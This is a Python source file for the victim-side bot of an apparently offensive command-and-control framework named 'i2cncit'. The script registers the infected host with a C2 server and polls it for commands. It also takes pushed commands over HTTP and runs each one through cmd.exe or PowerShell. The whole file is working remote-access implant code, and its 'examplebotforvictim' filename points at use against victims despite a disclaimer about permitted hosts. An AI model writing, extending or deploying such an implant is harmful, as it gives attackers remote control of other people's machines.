#!/usr/bin/env python3
"""examplebotforvictim.py -- reference agent for the i2cncit C2 framework.

This is a *reference implementation* used to test a deployment end to end: it
polls ``pcnc.py`` for commands, runs them in a shell and prints the output
locally. It is deliberately plain HTTP so it can be dropped onto a host, and it
is not hardened for production use. Run it only on hosts you own or have
explicit permission to operate on.

Environment
----------
``C2_URL``        base URL of the control server (e.g. ``http://10.0.0.5:8080``)
``C2_TOKEN``      shared secret, must match the server's ``C2_TOKEN``
``BOT_LISTEN_HOST``/``BOT_PORT``  address the agent listens on (default 0.0.0.0:80)
``BOT_ALLOWED_C2`` comma separated list of C2 addresses allowed to push commands
``BOT_REDACT_OUTPUT`` set to 1 to keep command output out of the agent's stdout
"""

from __future__ import annotations

import hashlib
import hmac
import logging
import os
import socket
import subprocess
import threading
import time
import uuid

import requests
from flask import Flask, jsonify, request

LOG = logging.getLogger("i2cncit.agent")

C2_URL = os.environ.get("C2_URL", "http://YOUR-C2-IP:8080").rstrip("/")
C2_TOKEN = os.environ.get("C2_TOKEN", "").strip()
BOT_LISTEN_HOST = os.environ.get("BOT_LISTEN_HOST", "0.0.0.0")
BOT_PORT = int(os.environ.get("BOT_PORT", "80"))
BOT_POLL_INTERVAL = int(os.environ.get("BOT_POLL_INTERVAL", "10"))
BOT_POLL_MAX_BACKOFF = int(os.environ.get("BOT_POLL_MAX_BACKOFF", "120"))
BOT_REDACT_OUTPUT = os.environ.get("BOT_REDACT_OUTPUT", "").strip().lower() in {
    "1",
    "true",
    "yes",
}

POWERSHELL_PREFIX = "ps:"
COMMAND_TIMEOUT = 60

app = Flask(__name__)


def auth_headers() -> dict[str, str]:
    return {"Authorization": f"Bearer {C2_TOKEN}"} if C2_TOKEN else {}


def allowed_c2_hosts() -> set[str]:
    raw = os.environ.get("BOT_ALLOWED_C2", "")
    return {h.strip() for h in raw.split(",") if h.strip()}


def bot_id() -> str:
    hostname = socket.gethostname() or "unknown-host"
    try:
        node = uuid.getnode()
        suffix = f"{node & 0xFFFFFF:012x}"
    except (ValueError, TypeError):
        suffix = "000000000000"
    return f"{hostname}_{suffix}"


BOT_ID = bot_id()

# Agent-side state, always touched under _STATE_LOCK.
_STATE_LOCK = threading.Lock()
_LAST_COMMAND_ID: str | None = None


def local_address() -> str | None:
    """Best-effort view of this host's address and the port we listen on.

    Reporting the port lets the C2 dial the push endpoint; no traffic is sent
    (the datagram socket is never used to transmit).
    """
    try:
        with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as sock:
            sock.connect(("192.0.2.1", 80))
            address = sock.getsockname()[0]
    except OSError:
        return None
    return f"{address}:{BOT_PORT}" if address else None


# --------------------------------------------------------------------------
# command execution
# --------------------------------------------------------------------------


def execute_command(cmd: str) -> None:
    """Run one command. ``ps:`` selects PowerShell, everything else uses cmd.exe."""
    shell = "cmd"
    script = cmd
    if cmd.lower().startswith(POWERSHELL_PREFIX):
        shell = "powershell"
        script = cmd[len(POWERSHELL_PREFIX) :].strip()

    if shell == "powershell":
        argv = ["powershell.exe", "-NoProfile", "-NonInteractive", "-Command", script]
    else:
        argv = ["cmd.exe", "/C", script]

    LOG.info("Executing with %s: %s", shell, script)
    try:
        result = subprocess.run(
            argv, capture_output=True, text=True, timeout=COMMAND_TIMEOUT, check=False
        )
    except FileNotFoundError:
        LOG.error("%s not available on this host", argv[0])
        return
    except subprocess.TimeoutExpired:
        LOG.error("Command timed out after %ss", COMMAND_TIMEOUT)
        return
    if result.stdout.strip():
        LOG.info(
            "Output: %s",
            result.stdout.strip() if not BOT_REDACT_OUTPUT else "<redacted>",
        )
    if result.stderr.strip():
        LOG.error(
            "Stderr: %s",
            result.stderr.strip() if not BOT_REDACT_OUTPUT else "<redacted>",
        )


# --------------------------------------------------------------------------
# agent API (push channel)
# --------------------------------------------------------------------------


@app.after_request
def _security_headers(response):
    response.headers.setdefault("X-Content-Type-Options", "nosniff")
    response.headers.setdefault("Cache-Control", "no-store")
    return response


def check_caller() -> tuple[bool, str]:
    """A push request is honoured only from an allowed, authenticated C2."""
    if C2_TOKEN:
        supplied = request.headers.get("X-Auth-Token", "").strip()
        header = request.headers.get("Authorization", "")
        if header[:7].lower() == "bearer ":
            supplied = header[7:].strip()
        if not supplied or not _digest_equal(supplied, C2_TOKEN):
            return False, "bad token"
    allowed = allowed_c2_hosts()
    if allowed and (request.remote_addr or "") not in allowed:
        return False, "source not allowed"
    return True, ""


def _digest_equal(left: str, right: str) -> bool:
    return hmac.compare_digest(
        hashlib.sha256(left.encode()).hexdigest(),
        hashlib.sha256(right.encode()).hexdigest(),
    )


def parse_command_body() -> dict:
    body = request.get_json(silent=True)
    return body if isinstance(body, dict) else {}


@app.route("/ping")
def ping():
    ok, reason = check_caller()
    if not ok:
        return jsonify({"error": reason}), 401 if reason == "bad token" else 403
    return "pong"


@app.route("/run", methods=["POST"])
def run_from_push():
    ok, reason = check_caller()
    if not ok:
        return jsonify({"error": reason}), 401 if reason == "bad token" else 403
    body = parse_command_body()
    cmd = body.get("cmd")
    if not isinstance(cmd, str) or not cmd.strip():
        return jsonify({"error": "missing cmd"}), 400
    with _STATE_LOCK:
        global _LAST_COMMAND_ID
        _LAST_COMMAND_ID = None  # a push supersedes the poll queue
    threading.Thread(target=execute_command, args=(cmd,), daemon=True).start()
    return jsonify({"status": "running"})


@app.route("/health")
def health():
    return jsonify({"botid": BOT_ID, "auth_required": bool(C2_TOKEN)})


def backoff(after_failures: int) -> int:
    """Exponential backoff from the poll interval, capped at BOT_POLL_MAX_BACKOFF."""
    return min(
        BOT_POLL_INTERVAL * (2 ** min(max(after_failures, 0), 6)), BOT_POLL_MAX_BACKOFF
    )


# --------------------------------------------------------------------------
# polling loop
# --------------------------------------------------------------------------


def handle_command(cmd: object, command_id: str) -> None:
    """Execute a command once per distinct ``command_id``."""
    global _LAST_COMMAND_ID
    if not isinstance(cmd, str) or not cmd.strip():
        return
    if command_id and command_id == _LAST_COMMAND_ID:
        return
    with _STATE_LOCK:
        _LAST_COMMAND_ID = command_id or None
    threading.Thread(target=execute_command, args=(cmd,), daemon=True).start()


def poll_commands() -> None:
    failures = 0
    while True:
        try:
            response = requests.get(
                f"{C2_URL}/getcmd/{BOT_ID}",
                timeout=10,
                headers=auth_headers(),
            )
            if response.status_code == 401:
                LOG.error("C2 rejected our token; check C2_TOKEN/C2_TOKEN_FILE.")
                failures += 1
            elif response.status_code == 429:
                LOG.warning("C2 is rate limiting us; slowing down.")
                failures += 1
            elif response.ok:
                failures = 0
                text = response.text.strip()
                if text:
                    payload = {}
                    if text.startswith("{"):
                        try:
                            payload = response.json()
                        except ValueError:
                            payload = {}
                    if isinstance(payload, dict) and "cmd" in payload:
                        handle_command(payload.get("cmd"), str(payload.get("id", "")))
                    else:
                        # Legacy plain-text command body.
                        handle_command(text, text)
            else:
                LOG.warning("Unexpected HTTP %s from C2.", response.status_code)
        except requests.RequestException as exc:
            LOG.warning("Polling failed: %s", exc)
            failures += 1
        time.sleep(backoff(failures))


def register_loop() -> None:
    """Keep the bot on the C2 roster, retrying from the poll interval on failure."""
    failures = 0
    while True:
        try:
            response = requests.post(
                f"{C2_URL}/register",
                json={"botid": BOT_ID, "addr": local_address()},
                timeout=10,
                headers=auth_headers(),
            )
            if response.status_code == 401:
                LOG.error("C2 rejected our registration token; check C2_TOKEN.")
                failures += 1
            elif response.ok:
                failures = 0
            else:
                LOG.warning("Registration returned HTTP %s.", response.status_code)
        except requests.RequestException as exc:
            LOG.warning("Registration failed: %s", exc)
            failures += 1
        time.sleep(backoff(failures))


def main() -> None:
    logging.basicConfig(
        level=getattr(
            logging, os.environ.get("BOT_LOG_LEVEL", "INFO").upper(), logging.INFO
        ),
        format="%(asctime)s %(levelname)-8s %(name)s: %(message)s",
    )
    LOG.info("Agent started as %s", BOT_ID)
    if not C2_TOKEN:
        LOG.warning("C2_TOKEN is not set: the agent cannot authenticate to the C2.")
    threading.Thread(target=register_loop, daemon=True).start()
    threading.Thread(target=poll_commands, daemon=True).start()
    LOG.info("Listening on %s:%s (push endpoint /run)", BOT_LISTEN_HOST, BOT_PORT)
    app.run(host=BOT_LISTEN_HOST, port=BOT_PORT)


if __name__ == "__main__":
    main()
